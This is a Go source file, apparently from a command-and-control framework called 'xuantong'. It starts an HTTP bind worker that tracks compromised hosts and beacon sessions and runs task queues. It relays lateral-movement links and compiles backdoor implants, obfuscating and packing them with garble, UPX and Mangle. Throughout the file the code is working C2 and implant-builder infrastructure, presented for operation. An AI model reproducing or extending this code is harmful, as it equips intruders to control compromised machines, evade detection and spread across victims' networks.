// Package httpworker 装配 HTTP 传输的 bind worker：
// 指令传输（协议可插拔）+ 主机/任务自治 + 后门编译 + ListenerWorkerService。
//
// http_bind_worker 是一个完整独立的 C2：主机、任务队列、执行结果、路由、密钥都在本机，
// 既不读取 master 的配置，也不依赖 master 存活；启动时不发起注册，
// 由操作员在 master 前端按 IP、端口与终端输出的 16 位接入密钥添加节点，
// master 之后按需经 gRPC 回连本节点调用（平时不保持连接，见 docs/rpc-spec.md）。
//
// 实时能力（超级终端 / PTY 会话）不在本进程：HTTP 轮询没有实时长连接，
// 终端通道由 websocket_bind_worker 承载。
package httpworker

import (
	"crypto/tls"
	"encoding/hex"
	"fmt"
	"log"
	"net"
	"os"
	"os/signal"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"time"

	"xuantong/internal/httpworker/builder"
	"xuantong/internal/httpworker/hostmgr"
	"xuantong/internal/httpworker/httplisten"
	"xuantong/internal/httpworker/lateral"
	"xuantong/internal/httpworker/localcfg"
	"xuantong/internal/httpworker/profilekey"
	"xuantong/internal/httpworker/rpcserver"
	"xuantong/internal/httpworker/transport"
	"xuantong/pkg/beaconprofile"
	"xuantong/pkg/httplimit"
	"xuantong/pkg/model"
	xtversion "xuantong/pkg/version"
	pb "xuantong/sdk/proto"
	"xuantong/sdk/routes"
	pbrpc "xuantong/sdk/rpc"
	"xuantong/sdk/workersdk"
)

// Version 是 http_bind_worker 版本号（与发布包、SDK、控制台统一）。
const Version = xtversion.Version

// Spec 是本 worker 实现的规范标识（随 GetStatus 上报，master 据此做版本路由）。
const Spec = "http/v1"

// Options 是启动 http_bind_worker 所需的参数。
type Options struct {
	Local *localcfg.Config // 本地配置（http_bind_worker.json）
	Debug bool

	// ConfigPath 是本地配置文件路径（ModConfig 改公开地址后写回此文件）；
	// 为空时只改内存（测试装配）。
	ConfigPath string
}

// Run 启动 http_bind_worker，阻塞直到收到退出信号。
func Run(opts Options) error {
	cfg := opts.Local

	// 本节点自有库：主机、目录缓存、任务日志
	if _, err := model.Connect(cfg.DB, opts.Debug); err != nil {
		return fmt.Errorf("打开节点库失败：%w", err)
	}
	// WAL 定期 checkpoint：回收 -wal 日志文件，避免写入多的库日志无限增长。
	defer model.StartCheckpointLoop(model.DB)()
	if err := model.AutoMigrate(model.DB, model.EndpointModels()...); err != nil {
		return fmt.Errorf("迁移节点库失败：%w", err)
	}
	// 不自动回填旧行的 session_key：v2 会话密钥是 32 字节随机值，
	// 把旧 host id 或 beacon_id 填进去会被误当成有效密钥，导致 persist_session=false
	// 的主机无法触发重新握手。旧行保留但保持离线，由操作员手工清理。

	hosts := hostmgr.New()
	// 容量上限：会话表与主机台账都不得无界增长（见 openspec 的 beacon-session 能力）。
	hosts.SetMaxSessions(cfg.Limits.MaxSessions)
	hosts.Logf = func(path, msg string) { model.SystemLog(path, msg) }
	// 内存会话在重启后为空：按 beacon_id 回查主机库里的 session_key，
	// 命中即恢复，否则后门会在下一次请求时收到会话失效并自动重新握手。
	// 一并取回后端上报的心跳参数：恢复出来的会话按同一口径推导存活期，
	// 到期即淘汰，后端重新握手时得以恢复为活跃会话。
	hosts.RecoverSessionFn = func(beaconID string) ([]byte, int, int, bool) {
		if model.DB == nil {
			return nil, 0, 0, false
		}
		var h model.HostInfo
		if err := model.DB.Select("session_key", "sleep_time", "jitter_percent").
			Where("id=?", beaconID).Take(&h).Error; err != nil {
			return nil, 0, 0, false
		}
		key, err := hex.DecodeString(h.SessionKey)
		if err != nil || len(key) != 32 {
			// v2 会话密钥固定 32 字节；长度不符说明是旧行或损坏数据，按不可恢复处理。
			return nil, 0, 0, false
		}
		sleepSeconds, _ := strconv.Atoi(h.SleepTime)
		return key, sleepSeconds, h.JitterPercent, true
	}

	// 正常启动才生成控制面密钥材料：--init 在进入 Run 之前已经退出。
	if created, err := cfg.EnsureBeaconSalt(); err != nil {
		return fmt.Errorf("生成 beacon salt 失败：%w", err)
	} else if created && opts.ConfigPath != "" {
		if err := cfg.Save(opts.ConfigPath); err != nil {
			return fmt.Errorf("保存 beacon salt 失败：%w", err)
		}
	}
	// 监听器秘密：编译期用它从载荷标识派生载荷密钥，握手时用它重新派生并校验
	// 载荷证明。**绝不轮换**——轮换会让全部存量载荷的证明校验失败。
	if created, err := cfg.EnsurePayloadSecret(); err != nil {
		return fmt.Errorf("生成监听器秘密失败：%w", err)
	} else if created && opts.ConfigPath != "" {
		if err := cfg.Save(opts.ConfigPath); err != nil {
			return fmt.Errorf("保存监听器秘密失败：%w", err)
		}
	}
	payloadSecret, err := cfg.PayloadSecretBytes()
	if err != nil {
		return fmt.Errorf("读取监听器秘密失败：%w", err)
	}
	// 横向链路中继路径首启生成后必须落盘：重启换路径会让未撤销链路的中继
	// 地址失效。只回写 lateral.route 一个字段，保留运维的其它手工修改。
	if opts.ConfigPath != "" && cfg.Lateral.Route != "" {
		if err := localcfg.PatchConfig(opts.ConfigPath, cfg, func(c *localcfg.Config) error {
			if c.Lateral.Route == "" {
				c.Lateral.Route = cfg.Lateral.Route
			}
			return nil
		}); err != nil {
			return fmt.Errorf("保存横向链路配置失败：%w", err)
		}
	}
	// 控制面 HTTPS 没指定证书时自签一份：进程间证书已下线，
	// 控制面 TLS 只服务后门回连，与进程间通讯无关。
	var fallbackCert, fallbackKey string
	if cfg.Profile.TLS.Enabled && cfg.Profile.TLS.CertFile == "" {
		certs, err := pbrpc.EnsureCerts(cfg.CertDir, []string{cfg.Listen, cfg.PublicAddr})
		if err != nil {
			return fmt.Errorf("准备控制面自签证书失败：%w", err)
		}
		fallbackCert, fallbackKey = certs.CertFile, certs.KeyFile
	}
	mat, err := profilekey.Prepare(cfg.RSAKeyFile(), cfg.Profile.Crypto.RSABits,
		cfg.Profile.TLS.Enabled, cfg.Profile.TLS.CertFile, cfg.Profile.TLS.KeyFile,
		cfg.Profile.TLS.PinSHA256, fallbackCert, fallbackKey)
	if err != nil {
		return fmt.Errorf("准备控制面密钥材料失败：%w", err)
	}
	if mat.TLSEnabled {
		cfg.Profile.TLS.PinSHA256 = mat.TLSPin
	}

	// 控制面 handler
	handler := &httplisten.Handler{
		RSAKey:   mat.RSA,
		Hosts:    hosts,
		DB:       model.DB,
		MaxHosts: cfg.Limits.MaxHosts,
		Logf:     func(path, msg string) { model.SystemLog(path, msg) },
		// 握手限流：未认证即可触发的 RSA 私钥运算必须有闸。
		HandshakeLimiter: httplimit.NewRateLimiter(httplimit.DefaultRateBurst,
			httplimit.DefaultRatePerSecond),
		// 载荷身份校验：监听器秘密只在进程内使用，绝不进 meta_json。
		// 证明模式与绑定策略读 profile，随塑形配置下发即时生效。
		PayloadSecret: payloadSecret,
	}
	handler.SetProfile(cfg.Profile)
	// 注册已实现的协议实现，再按配置选中
	transport.Register(handler)
	if _, ok := transport.Lookup(cfg.Protocol); !ok {
		return fmt.Errorf("不支持的指令传输协议：%s（已注册：%v）", cfg.Protocol, transport.Supported())
	}

	// 编译管理器：模板与编译临时目录都在本节点自己的 beacons 目录下。
	// 数据面（RSERVER/RPORT/RAPI）在收到 Generate 请求时按所选文件 worker 写入。
	host, port := splitAddr(cfg.PublicAddr)
	bld := &builder.Builder{
		BeaconsDir:   cfg.Builder.BeaconsDir,
		Protocol:     cfg.Protocol,
		WorkDir:      filepath.Join(cfg.Builder.BeaconsDir, "temp"),
		OutputDir:    filepath.Join(cfg.Builder.BeaconsDir, "out"),
		Yun:          cfg.BaiduYun,
		Server:       host,
		Port:         port,
		Control:      cfg.Routes[:routes.ControlCount],
		RSAPublicKey: mat.RSAPublicPEM,
		BeaconSalt:   cfg.Profile.Crypto.BeaconSalt,
		TLSEnabled:   mat.TLSEnabled,
		TLSPin:       mat.TLSPin,
		// 监听器秘密只参与派生：编译期用它算出载荷密钥写进产物，
		// 秘密本身绝不进产物字节。
		PayloadSecret: payloadSecret,
		GoBin:         orDefault(cfg.Builder.Go, "go"),
		GarbleBin:     orDefault(cfg.Builder.Garble, "garble"),
		UPXBin:        orDefault(cfg.Builder.UPX, "upx"),
		MangleBin:     orDefault(cfg.Builder.Mangle, "Mangle"),
		MingwGCC:      orDefault(cfg.Builder.MingwGCC, "x86_64-w64-mingw32-gcc"),
		MingwStrip:    orDefault(cfg.Builder.MingwStrip, "x86_64-w64-mingw32-strip"),
		LegacyGoBin:   strings.TrimSpace(cfg.Builder.GoLegacy),
		LegacyWindows: cfg.Builder.LegacyWindows,
	}
	bld.SetProfile(cfg.Profile)

	// 清掉上次运行残留的编译临时目录与产物：进程被 kill 时 defer 不会执行，
	// 残留的源码树里带着 payload_key（可据此伪造载荷证明），产物则是可直接
	// 投放的植入体。此刻还没有进行中的编译，目录里的一定是残留。
	if err := bld.CleanupStale(); err != nil {
		log.Printf("清理编译残留失败：%v", err)
	}

	// 控制面引擎可换：塑形配置热改时重建引擎并原子切换（不中断监听）。
	disp := &dispatcher{}

	// 横向链路：中继端点与控制面共用同一 HTTP(S) 服务，但使用独立随机路径。
	// TLS 证书与控制面一致；叶子虚拟连接在链路上再跑同一 scheme。
	var lateralTLS *tls.Config
	if mat.TLSEnabled {
		cert, err := tls.LoadX509KeyPair(mat.CertFile, mat.KeyFile)
		if err != nil {
			return fmt.Errorf("加载横向链路 TLS 证书失败：%w", err)
		}
		lateralTLS = &tls.Config{Certificates: []tls.Certificate{cert}, MinVersion: tls.VersionTLS12}
	}
	lateralMgr := lateral.NewManager(lateral.Options{
		DB:         model.DB,
		Secret:     payloadSecret,
		PublicAddr: cfg.PublicAddr,
		TLS:        mat.TLSEnabled,
		Route:      cfg.Lateral.Route,
		Control:    disp,
		TLSConfig:  lateralTLS,
		MaxLinks:   cfg.Lateral.MaxLinks,
		MaxDepth:   cfg.Lateral.MaxDepth,
		MaxStreams: cfg.Lateral.MaxStreams,
		PendingTTL: time.Duration(cfg.Lateral.PendingTTLSeconds) * time.Second,
		OfflineTTL: time.Duration(cfg.Lateral.OfflineTTLSeconds) * time.Second,
		// 叶子数据面中转默认关闭；白名单已在配置层校验（非法即启动失败）。
		Relay: cfg.Lateral.Relay,
		Logf:  func(path, msg string) { model.SystemLog(path, msg) },
	})
	defer lateralMgr.Close()
	handler.Lateral = lateralMgr

	if err := remountControlPlane(handler, cfg.Routes, disp); err != nil {
		return fmt.Errorf("注册控制面路由失败：%w", err)
	}

	// 塑形配置已生效：与上次生效的快照比对，对称字段变更会让存量载荷失联。
	recordProfileSnapshot(cfg, opts.ConfigPath)

	// ListenerWorkerService：master 按需回连本节点调用
	rpcSrv := &rpcserver.Server{
		Name: cfg.Name, Protocol: cfg.Protocol, Version: Version,
		Started:    time.Now(),
		Hosts:      hosts,
		Builder:    bld,
		Lateral:    lateralMgr,
		DB:         model.DB,
		Logf:       func(path, msg string) { model.SystemLog(path, msg) },
		PublicAddr: cfg.PublicAddr,
		Routes:     cfg.Routes,
		// 握手拒绝诊断：探活详情里带上最近被拒握手（时间戳越界、载荷证明不符等），
		// 让「节点在线但主机不上线」有可读原因。
		HandshakeReporter: handler,
		Persist: func(addr string) error {
			if opts.ConfigPath == "" {
				return nil // 测试/嵌入式装配：只改内存
			}
			// 定点回写：只改对外地址。整份覆盖会把运维在运行期手改的
			// 塑形配置等字段吞掉。
			if err := localcfg.PatchConfig(opts.ConfigPath, cfg, func(c *localcfg.Config) error {
				c.PublicAddr = addr
				return nil
			}); err != nil {
				return err
			}
			cfg.PublicAddr = addr
			return nil
		},
	}

	// 先建立 gRPC 监听，确认端口可用后再打印接入密钥：密钥必须在服务可用后才输出。
	lis, err := net.Listen("tcp", cfg.RPCListen)
	if err != nil {
		return fmt.Errorf("监听 gRPC 失败：%w", err)
	}

	errCh := make(chan error, 2)
	go func() { errCh <- runControlPlane(opts, mat, disp) }()
	go func() { errCh <- runRPC(rpcSrv, opts, lis) }()

	model.SystemLog("http_bind_worker 启动", "节点 "+cfg.Name+" 协议 "+cfg.Protocol)
	log.Printf("http_bind_worker %s 已启动（协议 %s / 控制面 %s / gRPC %s）",
		cfg.Name, cfg.Protocol, cfg.Listen, cfg.RPCListen)
	workersdk.PrintAccessKeyFor(opts.ConfigPath, cfg.Keys.AccessKey)
	log.Printf("请在 master 前端“节点管理”添加节点：IP 填本机可达地址，端口填 %s，密钥填上面的 16 位串",
		gRPCPort(cfg.RPCListen))

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, syscall.SIGINT, syscall.SIGTERM)
	select {
	case err := <-errCh:
		return err
	case s := <-sig:
		log.Println("收到退出信号，http_bind_worker 停止：", s)
		return nil
	}
}

// runControlPlane 启动控制面监听。
//
// 路由已在 Run 中注册进 dispatcher；这里只负责起 HTTP(S) 服务。
func runControlPlane(opts Options, mat *profilekey.Material, disp *dispatcher) error {
	log.Printf("控制面监听：%s（scheme=%s profile=%s tls=%v pin=%s）",
		opts.Local.Listen, opts.Local.Profile.Scheme(), opts.Local.Profile.Name,
		opts.Local.Profile.TLS.Enabled, opts.Local.Profile.TLS.PinSHA256)
	if mat != nil && mat.TLSEnabled {
		return workersdk.ServeTLS(opts.Local.Listen, mat.CertFile, mat.KeyFile, disp, workersdk.ControlTimeout)
	}
	return workersdk.ServeHTTP(opts.Local.Listen, disp, workersdk.ControlTimeout)
}

// runRPC 启动 ListenerWorkerService gRPC 服务（监听器已在 Run 中建好）。
// 明文传输 + 单令牌：本节点接入密钥（master 调用时携带）。
func runRPC(s *rpcserver.Server, opts Options, lis net.Listener) error {
	srv := workersdk.NewWorkerRPCServer(opts.Local.Keys.AccessKey)
	pb.RegisterListenerWorkerServiceServer(srv, s)
	return srv.Serve(lis)
}

// gRPCPort 从监听地址中取出端口，供“前端添加节点”提示使用。
func gRPCPort(listen string) string {
	if _, port, err := net.SplitHostPort(listen); err == nil {
		return port
	}
	return listen
}

// splitAddr 把 1.2.3.4:27001 拆成 host 与 port。
func splitAddr(addr string) (string, string) {
	host, port, err := net.SplitHostPort(addr)
	if err != nil {
		return addr, ""
	}
	return host, port
}

func orDefault(v, def string) string {
	if v == "" {
		return def
	}
	return v
}

// recordProfileSnapshot 把本次生效的塑形配置记为快照，供下次启动比对。
//
// 塑形配置由部署者在本机配置里维护，改动只在重启后生效。对称字段
// （挂载前缀、信封字段名、编码、响应状态码等）一旦变更，存量载荷会失联——
// 这里在启动日志里把失联后果与涉及的字段名点明，替代旧的远程下发确认流程。
func recordProfileSnapshot(cfg *localcfg.Config, configPath string) {
	const logPath = "/http_bind_worker/profile"
	if cfg.ProfileApplied != nil {
		impact := beaconprofile.DiffClassify(*cfg.ProfileApplied, cfg.Profile)
		if impact.HasWireBreak() {
			model.SystemLog(logPath, "塑形配置的对称字段已变更，存量载荷会失联，需重新生成并部署载荷："+
				strings.Join(impact[beaconprofile.ImpactWireBreak], "、"))
		}
	}
	snapshot := cfg.Profile
	cfg.ProfileApplied = &snapshot
	if configPath == "" {
		return // 测试/嵌入式装配：只改内存
	}
	// 定点回写：只写塑形快照。整份覆盖会把运维在运行期手改的塑形配置吞掉——
	// 那正是「改了没生效」最难排查的一类现象。
	if err := localcfg.PatchConfig(configPath, cfg, func(c *localcfg.Config) error {
		c.ProfileApplied = &snapshot
		return nil
	}); err != nil {
		model.SystemLog(logPath, "保存塑形配置快照失败："+err.Error())
	}
}
